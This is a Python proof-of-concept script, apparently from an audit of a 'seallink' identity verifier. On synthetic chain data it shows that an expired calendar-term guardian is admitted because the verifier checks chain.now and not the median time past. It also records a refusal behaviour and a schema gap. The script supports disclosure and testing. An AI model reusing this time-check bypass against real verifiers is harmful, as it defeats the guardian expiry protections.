#!/usr/bin/env python3
"""PoC for H-S3-19 (Class I — MEDIUM Live Calendar-Term Bypass + Class II Spec/Schema Gaps):
  1. Part A (Class I — LIVE EXPLOIT):
     On a ward with a calendar-term guardian (`term = {"mode": "calendar", "not_after_unix": T_term,
     "ceiling_height": 760000}`), when `chain.now = T_term - 50 < T_term` BUT BOTH
     `credible_utc_interval = [T_term - 100, T_term + 100]` (`t_high > T_term` — straddling!)
     AND `tip_median_time_past = T_term + 50` (BIP-113 MTP ALREADY PAST `T_term`!),
     `verify_ward_approvals` L9212 uses `eval_t = _decision_now(chain) = chain.now`,
     ADMITTING the straddling/expired calendar-term guardian!
     Negative Control: Once `chain.now >= T_term`, refuses `GUARDIAN_INACTIVE`.
  2. Part B (Class II): Untrusted origin issuer (omitted from `trusted_origin_issuer_pins`)
     unconditionally refuses `ORIGIN_UNVERIFIED` at L6265 (zero constraints-only mode).
  3. Part C (Class II — Schema Gap): Autonomous `origin_class = "person"` carrying
     `claims.majority_commitment` and NO `guardian_policy` PASSES strict Draft 2020-12
     `schemas/origin.schema.json` validation and is admitted by Tier1Verifier ONLY via the
     undocumented guard `and "guardian_policy" in op` at L6602 (without opening majority_unix)!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h-s3-19:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h-s3-19:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def main() -> None:
    tip_h = 750000
    t_term = 1770000000
    now = t_term - 50  # chain.now is 50s BEFORE T_term, while t_high = T_term + 100 AND MTP = T_term + 50!
    blks = {_bh(h): h for h in range(748000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}

    fk = _kp("funder")
    ftx = _h32("fund")
    ki_o, ki_cred = _kp("iss-o"), _kp("iss-cred")
    kd, ka, kc, kw_o, k_bs, k_ss = _kp("disp"), _kp("arb"), _kp("chal"), _kp("ward"), _kp("bs"), _kp("ss")
    kg1_o, kg1_gr, kg1_s = _kp("g1-o"), _kp("g1-gr"), _kp("g1-s")

    ch: dict[str, Any] = {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 10, "tip_first_sight": now - 5, "now": now, "clock_watermark": now - 100,
        "tip_median_time_past": t_term + 50,  # BIP-113 MTP ALREADY PAST T_term!
        "credible_utc_interval": [t_term - 100, t_term + 100],  # Straddles T_term (t_high > T_term)!
        "best_header_height": tip_h, "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [{"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True}, {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True}],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(748000), "block_time": btimes["748000"], "confirmed_height": 748000, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1_000_000}}}},
    }

    def w_in(ptx: str = ftx, pv: int = 0, ki: dict[str, Any] = fk) -> dict[str, Any]:
        return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

    def add_tx(txid: str, h: int, outputs: dict[str, Any], inputs: list[dict[str, Any]] | None = None, opret: str | None = None) -> None:
        outs = copy.deepcopy(outputs)
        if opret is not None and "0" not in outs:
            outs["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
        ch["txs"][txid] = {"block_hash": _bh(h), "block_time": btimes[str(h)], "confirmed_height": h, "inputs": inputs if inputs is not None else [w_in()], "outputs": outs}

    def add_name(name: str, reg: dict[str, Any], pol: dict[str, Any], val: dict[str, Any], fh: int, uh: int) -> None:
        rec = make_name_history(name, reg, pol, val, first_height=fh, update_height=uh, firstupdate_self_funded=True)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = btimes[str(u["confirmed_height"])]
        ch["names"][name] = rec

    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name("id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, 748000, 748100)

    g1_reg = {"txid": _h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    add_name("id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_gr["xonly"]}}, 748000, 748100)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bs, ss, ros, vac, rs = _h32("bs"), _h32("ss"), _h32("ros"), _h32("vac"), _h32("rs")
    add_tx(bs, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ss, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    for t in (ros, vac, rs):
        add_tx(t, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    maj_unix = t_term + 10_000_000  # Far in the future so majority does NOT straddle!
    maj_salt = _h32("ms")
    ds1 = _h32("ds1")
    q1 = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs, "vout": 0},
        "claims": {"intended_name": "id/ward1", "intended_owner_policy": kw_o["owner_pol"], "majority_commitment": sl.clause_commit(maj_salt, {"majority_unix": maj_unix})},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144, "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q1, "custody_change": q1, "effect_grant": q1, "routine_read": q1},
            "revision": 1, "revision_size": 1, "roster_seal": {"script_policy": vac_pol, "txid": ros, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(ds1, g1_pin), "slot": 1, "vacant_utxo": {"txid": vac, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {"arbiter_pk": ka["pk33"], "delay_blocks": 144, "disposer_pk": kd["pk33"], "mode": "dual_party_delayed", "recovery_seal": {"script_policy": vac_pol, "txid": rs, "vout": 0}},
        "network": "main", "origin_class": "person", "request_sha256": _h32("req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss, "vout": 0},
        "subject_initial_key": kw_o["xonly"], "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    oatx = _h32("oatx")
    add_tx(oatx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())
    w_reg = {"txid": _h32("w-fu"), "vout": 0}
    w_bnd = {"binding_mode": "initial", "genesis": GENESIS, "name": "id/ward1", "network": "main", "origin_id": oid, "owner_policy": kw_o["owner_pol"], "registration": w_reg, "seq": 1, "type": "seallink-name-binding/1"}
    btx = _h32("btx")
    ch["txs"][bs]["outputs"]["0"]["spent_by_txid"] = btx
    add_tx(btx, 748500, {}, inputs=[w_in(bs, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(w_bnd), reg_txid_hex=w_reg["txid"], reg_vout=0).hex())
    add_name("id/ward1", w_reg, kw_o["owner_pol"], {"link": {"origin": oid}}, 748400, 748600)

    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], kg1_s["pk33"])}
    g1_rec_p = {
        "activation_mode": "initial", "active_policy": act_pol, "active_vout": 1, "genesis": GENESIS,
        "guardian": g1_pin, "issuer": iss_role_pin, "network": "main", "origin_id": oid,
        "prev_outpoint": {"txid": vac, "vout": 0}, "revision": 1, "slot": 1,
        "term": {"ceiling_height": 760000, "mode": "calendar", "not_after_unix": t_term},
        "type": "seallink-guardian/1",
    }
    g1_rec_e = sl.sign_envelope(g1_rec_p, [ki_cred["sk"]])
    g1_a_e = sl.sign_envelope({
        "expires_at": btimes["748700"] + 3600, "genesis": GENESIS, "issued_at": btimes["748700"] - 60,
        "network": "main", "nonce": _h32("ga1"), "party_id": "g1", "party_name": "id/g1", "party_role": "guardian",
        "target_id": sl.object_id(g1_rec_p), "target_type": "seallink-guardian/1", "type": "seallink-assent/1",
    }, [kg1_gr["sk"]])
    act_tx = _h32("act1")
    ch["txs"][vac]["outputs"]["0"]["spent_by_txid"] = act_tx
    add_tx(act_tx, 748700, {"1": {"script_pubkey_hex": sl.compile_script_policy(act_pol)[0].hex(), "value_sat": 1000}}, inputs=[{"prev_txid": vac, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opret=sl.encode_opreturn(0x12, sl.content_addr(g1_rec_e)).hex())

    ob = {
        "guardian_assents": [g1_a_e], "guardian_records": [g1_rec_e],
        "initial_guardian_disclosures": {"1": {"salt_hex": ds1}}, "majority_salt_hex": maj_salt,
        "name_binding": w_bnd, "name_binding_txid": btx, "opened_majority_unix": maj_unix,
        "origin": orig_env, "origin_anchor_txid": oatx,
    }
    v = Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)

    peer_pin = {"name": "id/peer", "owner_policy": fk["owner_pol"], "registration": {"txid": _h32("pfu"), "vout": 0}}
    stmt_p = {
        "genesis": GENESIS, "guardian_context": {"event_class": "contract_assent", "origin_id": oid, "revision": 1, "ward_name": "id/ward1"},
        "issuer": {"name": "id/ward1", "owner_policy": kw_o["owner_pol"], "registration": w_reg},
        "network": "main", "not_after": now + 3600, "not_before": now - 60, "seq": 1,
        "statement_kind": "identity-link", "subject": {"peer": peer_pin, "relation": "contact"}, "type": "seallink-statement/1",
    }
    stmt_env = {
        "guardian_approvals": [
            {"guardian_name": "id/g1", "revision": 1, "signatures": {"policy": {"m": 1, "pks": [kg1_gr["xonly"]]}, "sigs": [{"pk": kg1_gr["xonly"], "sig": sl.schnorr_sign(sl.guardian_approval_digest(stmt_p, 1, "id/g1"), kg1_gr["sk"])}]}, "slot": 1}
        ],
        "payload": stmt_p,
    }

    # 1. Part A (Class I LIVE EXPLOIT): t_high = T_term+100 > T_term AND tip_median_time_past = T_term+50 > T_term,
    #    yet verify_ward_approvals L9212 uses _decision_now(chain) = chain.now < T_term -> ADMITS expired/straddling guardian!
    res_exp = v.verify_statement(stmt_env, ChainView(ch), origin_bundle=ob)
    assert res_exp.verdict == "ADMIT", res_exp
    # Negative Control Part A: Once chain.now == T_term, refuses GUARDIAN_INACTIVE!
    ch_past = copy.deepcopy(ch)
    ch_past["now"] = t_term
    res_past = v.verify_statement(stmt_env, ChainView(ch_past), origin_bundle=ob)
    assert res_past.verdict == "REFUSE" and res_past.refusal_code == "GUARDIAN_INACTIVE", res_past
    print("[EXPLOIT CONFIRMED — Part A] Calendar-term guardian ADMITTED despite t_high=T_term+100 > T_term AND tip_median_time_past=T_term+50 > T_term (L9212 uses chain.now instead of t_high/MTP)!")

    # 2. Part B (Class II): Untrusted origin issuer unconditionally refuses ORIGIN_UNVERIFIED at L6265 (no constraints-only mode!)
    v_untrusted = Tier1Verifier(trusted_origin_issuer_pins=[], enabled_modules=ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)
    assert v_untrusted.verify_origin_and_status(ob, ChainView(ch)) == (None, "ORIGIN_UNVERIFIED")
    print("[CLASS II — Part B] Untrusted origin issuer unconditionally refuses ORIGIN_UNVERIFIED at L6265 (no constraints-only mode implemented)")

    # 3. Part C (Class II Schema Gap): Autonomous person with claims.majority_commitment and NO guardian_policy
    #    PASSES strict Draft 2020-12 origin.schema.json and ADMITS via undocumented L6602 guard!
    bs2, ss2 = _h32("bs2"), _h32("ss2")
    add_tx(bs2, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ss2, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    auto_op = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs2, "vout": 0},
        "claims": {"intended_name": "id/auto-p", "intended_owner_policy": kw_o["owner_pol"], "majority_commitment": sl.clause_commit(maj_salt, {"majority_unix": maj_unix})},
        "genesis": GENESIS, "issuer": iss_role_pin, "name_recovery": {"mode": "none"},
        "network": "main", "origin_class": "person", "request_sha256": _h32("req-auto"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss2, "vout": 0},
        "subject_initial_key": kw_o["xonly"], "type": "seallink-origin/1",
    }
    auto_oe = sl.sign_envelope(auto_op, [ki_cred["sk"]])
    assert validate_against_schema("schemas/origin.schema.json", auto_oe, require_jsonschema=True) is None
    auto_oid = sl.object_id(auto_op)
    auto_atx = _h32("auto-atx")
    add_tx(auto_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(auto_oe)).hex())
    a_reg = {"txid": _h32("ap-fu"), "vout": 0}
    a_bnd = {"binding_mode": "initial", "genesis": GENESIS, "name": "id/auto-p", "network": "main", "origin_id": auto_oid, "owner_policy": kw_o["owner_pol"], "registration": a_reg, "seq": 1, "type": "seallink-name-binding/1"}
    a_btx = _h32("ap-btx")
    ch["txs"][bs2]["outputs"]["0"]["spent_by_txid"] = a_btx
    add_tx(a_btx, 748500, {}, inputs=[w_in(bs2, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(a_bnd), reg_txid_hex=a_reg["txid"], reg_vout=0).hex())
    add_name("id/auto-p", a_reg, kw_o["owner_pol"], {"link": {"origin": auto_oid}}, 748400, 748600)
    st_ap, err_ap = v.verify_origin_and_status({"name_binding": a_bnd, "name_binding_txid": a_btx, "origin": auto_oe, "origin_anchor_txid": auto_atx}, ChainView(ch))
    assert err_ap is None and st_ap is not None and st_ap["capacity"] == "autonomous", (st_ap, err_ap)
    print("[CLASS II — Part C] origin.schema.json ACCEPTS autonomous person with claims.majority_commitment (no guardian_policy); Tier1Verifier admits ONLY via undocumented L6602 guard!")
    print("ALL H-S3-19 ASSERTIONS PASSED (Class I — MEDIUM).")


if __name__ == "__main__":
    main()
